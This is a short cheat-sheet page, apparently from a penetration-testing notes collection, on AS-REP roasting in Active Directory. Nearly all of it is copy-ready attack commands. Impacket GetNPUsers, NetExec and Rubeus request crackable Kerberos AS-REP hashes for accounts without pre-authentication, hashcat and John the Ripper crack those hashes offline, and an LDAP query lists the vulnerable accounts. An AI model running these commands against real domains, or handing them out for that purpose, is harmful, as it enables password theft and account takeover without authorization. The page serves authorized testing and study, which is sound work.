# AS-REP Roasting

Back to [Initial Attacks](README.md) | Related: [Username - No Password](../ad/username-no-password.md)

Accounts with `DONT_REQ_PREAUTH` return a crackable AS-REP response without a password.

## Linux

```bash
impacket-GetNPUsers '<DOMAIN>/' -usersfile <USERS_FILE> \
  -dc-ip <DC_IP> -no-pass -format hashcat -outputfile <ASREP_OUTPUT>
```

```bash
nxc ldap <DC_IP> -u <USERS_FILE> -p '' --asreproast <ASREP_OUTPUT>
```

## Windows

```powershell
.\Rubeus.exe asreproast /format:hashcat /outfile:<ASREP_OUTPUT>
```

## Crack

```bash
hashcat -m 18200 <ASREP_OUTPUT> <WORDLIST> -r <RULE_FILE>
john --format=krb5asrep --wordlist=<WORDLIST> <ASREP_OUTPUT>
```

## Check the Flag

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  get search --filter '(userAccountControl:1.2.840.113556.1.4.803:=4194304)' \
  --attr sAMAccountName
```

Use the [BloodyAD](../ad/bloodyad.md) UAC operation only when authorized and only on an account you control.
